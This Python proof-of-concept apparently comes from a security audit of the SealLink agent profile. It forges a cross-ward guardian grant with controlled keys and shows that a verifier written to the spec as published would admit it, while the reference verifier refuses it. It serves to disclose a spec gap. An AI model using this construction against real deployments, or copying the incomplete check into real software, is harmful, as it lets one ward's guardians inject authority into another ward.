#!/usr/bin/env python3
"""PoC F-35 (H5-03, Class II HIGH): Cross-ward AuthorityFrame injection spec gap
in agent/guardian-message (SL-AGNT-004).

Clones vectors/trace-04-agent-guardian-intake.json with controlled guardian keys
for ward O_B and constructs a valid 2-of-2 guardian effect_grant + invocation
targeting a victim ward O_victim (target = "ward:<O_victim>", arguments.origin_id
= O_victim):
  - Satisfies EVERY normative check written in profiles/PROFILE-agent-v1.md:94-96
    (so a clean-room Go/Rust implementation following the spec admits it and
    injects a foreign AuthorityFrame from O_B's guardians into O_victim!).
  - Reference tools/seallink_verifier.py:15084 defends via its undocumented
    `wstate["origin_id"] != pinned_oid` check -> REFUSE GRANT_TARGET_UNAUTHORIZED.
  - Positive control: O_B -> O_B on O_B's host returns ADMIT.

Citations:
  - profiles/PROFILE-agent-v1.md:51, 91-96 (SL-AGNT-004)
  - tools/seallink_verifier.py:15077-15086 (_check_target_authority), 15550-15573
  - vectors/trace-04-agent-guardian-intake.json
"""

from __future__ import annotations

import copy
import hashlib
import json
from pathlib import Path
import re
import sys

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"


def main() -> None:
    t4 = json.loads((REPO_ROOT / "vectors" / "trace-04-agent-guardian-intake.json").read_text(encoding="utf-8"))

    ver = sv.Tier1Verifier(
        trusted_origin_issuer_pins=t4["trusted_origin_issuer_pins"],
        require_jsonschema=True,
    )
    ch4 = sv.ChainView(copy.deepcopy(t4["initial_chain_state"]))
    for st in t4["steps"]:
        if "chain_patch" in st:
            ch4.apply_patch(st["chain_patch"])

    st4 = t4["steps"][3]
    grant_v = t4[st4["grant_ref"]]["object"]
    inv4 = st4["invocation"]["object"]
    anchor_txid = inv4["payload"]["proof_path"][0]["issuance_txid"]
    old_spk = ch4.raw["txs"][anchor_txid]["outputs"]["0"]["script_pubkey_hex"]
    old_comm = sl.decode_opreturn(bytes.fromhex(old_spk))["commitment"]

    g_names = [g["object"]["payload"]["guardian"]["name"] for g in t4["guardian_records"]]
    origin_bundle = {
        "origin": t4["origin"]["object"],
        "origin_anchor_txid": t4["origin_anchor_txid"],
        "name_binding": t4["name_binding"]["object"],
        "name_binding_txid": t4["name_binding_txid"],
        "guardian_records": [g["object"] for g in t4["guardian_records"]],
        "guardian_assents": [ga["object"] for ga in t4["guardian_assents"]],
        "roster_records": [],
        "initial_guardian_disclosures": t4["initial_guardian_disclosures"],
    }
    raw_msg = t4["raw_message_utf8"].encode("utf-8")
    exec_cfg4 = copy.deepcopy(t4["executor_config"])

    # Controlled guardian keys + delivery key for ward O_B.
    sk_g1 = hashlib.sha256(b"poc35-h503-g1").digest()
    pk_g1 = sl.xonly_pubkey(sk_g1)
    sk_g2 = hashlib.sha256(b"poc35-h503-g2").digest()
    pk_g2 = sl.xonly_pubkey(sk_g2)
    sk_rc = hashlib.sha256(b"poc35-h503-rc").digest()
    pk_rc = sl.xonly_pubkey(sk_rc)

    def build_variant(target_oid: str, arg_oid: str, pinned_oid: str) -> tuple[dict, dict, dict, sv.ChainView, dict]:
        raw_x = copy.deepcopy(ch4.raw)
        for gn, new_pk in zip(g_names, [pk_g1, pk_g2]):
            u = raw_x["names"][gn]["updates"][-1]
            sb = bytes.fromhex(u["output_script_hex"])
            m = re.search(rb'"grant":"([0-9a-f]{64})"', sb)
            assert m is not None
            u["output_script_hex"] = sb.replace(m.group(1), new_pk.encode()).hex()

        ob_x = copy.deepcopy(origin_bundle)
        gp_x = copy.deepcopy(grant_v["payload"])
        gp_x["recipient"] = {"mode": "key", "key": pk_rc}
        gp_x["capabilities"][0]["target"] = f"ward:{target_oid}"
        old_approvals = grant_v["guardian_approvals"]
        g_x = sl.sign_guardian_envelope(
            gp_x,
            [
                {
                    "slot": old_approvals[0]["slot"],
                    "guardian_name": old_approvals[0]["guardian_name"],
                    "revision": old_approvals[0]["revision"],
                    "signers": [sk_g1],
                },
                {
                    "slot": old_approvals[1]["slot"],
                    "guardian_name": old_approvals[1]["guardian_name"],
                    "revision": old_approvals[1]["revision"],
                    "signers": [sk_g2],
                },
            ],
        )
        gid_x = sl.object_id(gp_x)
        iss_prep = {
            "genesis": gp_x["genesis"],
            "grant_content_addr": sl.content_addr(g_x),
            "grant_id": gid_x,
            "type": "seallink-issuance/1",
        }
        comm_x = sl.signing_digest(iss_prep).hex()
        raw_x["txs"][anchor_txid]["outputs"]["0"]["script_pubkey_hex"] = old_spk.replace(old_comm, comm_x)

        inv_p = copy.deepcopy(inv4["payload"])
        inv_p["proof_path"][0]["grant_id"] = gid_x
        inv_p["target"] = f"ward:{target_oid}"
        inv_p["arguments"]["origin_id"] = arg_oid
        inv_x = sl.sign_envelope(inv_p, [sk_rc])

        ob_x["guardian_assents"] = [
            sl.sign_envelope(ga["payload"], [sk_g]) for ga, sk_g in zip(ob_x["guardian_assents"], [sk_g1, sk_g2])
        ]
        ecfg_x = copy.deepcopy(exec_cfg4)
        ecfg_x["pinned_ward_origin_id"] = pinned_oid
        return inv_x, g_x, ob_x, sv.ChainView(raw_x), ecfg_x

    def spec_literal_cleanroom_sl_agnt_004(
        inv_x: dict, g_x: dict, ob_x: dict, cv_x: sv.ChainView, ecfg_x: dict
    ) -> tuple[bool, dict]:
        """Simulates a clean-room Go/Rust host implementing profiles/PROFILE-agent-v1.md:91-96 literally.

        Checks every normative clause written in SL-AGNT-004:
          1. pinned_ward_origin_id present & grant carries guardian_context + guardian_approvals[]
          2. guardian_context.event_class == "effect_grant"
          3a. verify_origin_bundle: status_seal unspent, roster_revision == guardian_context.revision == arguments.revision
          3b. verify_ward_approvals: valid 2-of-2 active unspent slots, pairwise-distinct names/regs/pks, quorum met
          3c. invocation.target == "ward:" + pinned_oid, arguments.origin_id == pinned_oid,
              arguments.subject_ward_name == ward_name, SHA256(raw_msg) == arguments.message_sha256
          NOTE: PROFILE-agent-v1.md:96 OMITS `wstate["origin_id"] == pinned_oid`!
        """
        pinned_oid = ecfg_x["pinned_ward_origin_id"]
        gp = g_x["payload"]
        ip = inv_x["payload"]
        args = ip["arguments"]
        j_tmp = sv.FencedJournal.from_dict(
            t4["initial_journal_state"], default_chain_scope=(ver.pinned_network, ver.pinned_genesis)
        )

        # Step 1 & 2
        assert pinned_oid and "guardian_context" in gp and "guardian_approvals" in g_x
        assert gp["guardian_context"]["event_class"] == "effect_grant"

        # Step 3a: Origin bundle & status_seal & roster revision
        wstate, err_ob = ver.verify_origin_and_status(ob_x, cv_x, journal=j_tmp)
        assert wstate is not None and err_ob is None, f"origin bundle failed: {err_ob}"
        assert wstate["capacity"] == "ward"
        roster_rev = wstate["roster"]["revision"]
        assert gp["guardian_context"]["revision"] == roster_rev
        assert args["revision"] == roster_rev

        # Step 3b: 2-of-2 guardian approvals quorum & active slots + recipient sig on invocation
        ok_wa, err_wa, _ = ver.verify_ward_approvals(g_x, wstate, cv_x, journal=j_tmp)
        assert ok_wa and err_wa is None, f"ward approvals failed: {err_wa}"
        sig_ok, sig_msg = sl.verify_envelope_signatures(inv_x, {"m": 1, "pks": [gp["recipient"]["key"]]})
        assert sig_ok, f"invocation signature failed: {sig_msg}"

        # Step 3c: EXACT checks listed in profiles/PROFILE-agent-v1.md:96
        ward_name = wstate["binding"]["name"]
        cond_target = ip["target"] == f"ward:{pinned_oid}"
        cond_arg_oid = args["origin_id"] == pinned_oid
        cond_ward_name = args["subject_ward_name"] == ward_name
        cond_msg_sha = hashlib.sha256(raw_msg).hexdigest() == args["message_sha256"]
        spec_admits = cond_target and cond_arg_oid and cond_ward_name and cond_msg_sha
        return spec_admits, wstate

    oid_b = sl.object_id(t4["origin"]["object"]["payload"])
    oid_victim = hashlib.sha256(b"victim-ward-O_A").hexdigest()
    assert oid_b != oid_victim

    # 1. Positive control: O_B -> O_B on O_B's host
    inv_pos, g_pos, ob_pos, cv_pos, ecfg_pos = build_variant(oid_b, oid_b, oid_b)
    j_pos = sv.FencedJournal.from_dict(
        t4["initial_journal_state"], default_chain_scope=(ver.pinned_network, ver.pinned_genesis)
    )
    r_pos = ver.admit_and_reserve(
        inv_pos, {"grants": [g_pos], "origin_bundle": ob_pos}, cv_pos, j_pos, ecfg_pos, raw_message_bytes=raw_msg
    )
    print(f"[pos-ctrl] O_B -> O_B (reference verifier)      : {r_pos.verdict} {r_pos.refusal_code}")
    assert r_pos.verdict == "ADMIT", r_pos

    # 2. Cross-ward attack: O_B's valid 2-of-2 guardian effect_grant targeting ward:<O_victim> on O_victim's host
    inv_x, g_x, ob_x, cv_x, ecfg_x = build_variant(oid_victim, oid_victim, oid_victim)

    # 2a. Clean-room spec-literal verifier (following PROFILE-agent-v1.md:94-96) ADMITS foreign AuthorityFrame!
    cleanroom_admits, wstate_x = spec_literal_cleanroom_sl_agnt_004(inv_x, g_x, ob_x, cv_x, ecfg_x)
    print(
        f"[spec-gap] O_B -> O_victim clean-room SL-AGNT-004: ADMIT={cleanroom_admits} "
        f"(verified wstate.origin_id={wstate_x['origin_id'][:12]}.. != pinned={oid_victim[:12]}..)"
    )
    assert cleanroom_admits is True
    assert wstate_x["origin_id"] == oid_b and wstate_x["origin_id"] != oid_victim

    # 2b. Reference Python verifier defends solely via seallink_verifier.py:15084 (`wstate["origin_id"] != pinned_oid`)
    j_cross = sv.FencedJournal.from_dict(
        t4["initial_journal_state"], default_chain_scope=(ver.pinned_network, ver.pinned_genesis)
    )
    r_cross = ver.admit_and_reserve(
        inv_x, {"grants": [g_x], "origin_bundle": ob_x}, cv_x, j_cross, ecfg_x, raw_message_bytes=raw_msg
    )
    print(f"[ref-code] O_B -> O_victim (seallink_verifier:15084): {r_cross.verdict} {r_cross.refusal_code}")
    assert r_cross.verdict == "REFUSE" and r_cross.refusal_code == "GRANT_TARGET_UNAUTHORIZED", r_cross

    # Confirm spec omission in profiles/PROFILE-agent-v1.md:94-96
    spec_lines = (REPO_ROOT / "profiles" / "PROFILE-agent-v1.md").read_text(encoding="utf-8").splitlines()
    sl_agnt_004_block = "\n".join(spec_lines[90:98])
    assert 'invocation.target == "ward:" + pinned_ward_origin_id' in sl_agnt_004_block
    assert "arguments.origin_id == pinned_ward_origin_id" in sl_agnt_004_block
    assert "wstate" not in sl_agnt_004_block and "root_grant" not in sl_agnt_004_block

    print("PASS: poc_35_cross_ward_authority_frame_spec_gap")


if __name__ == "__main__":
    main()
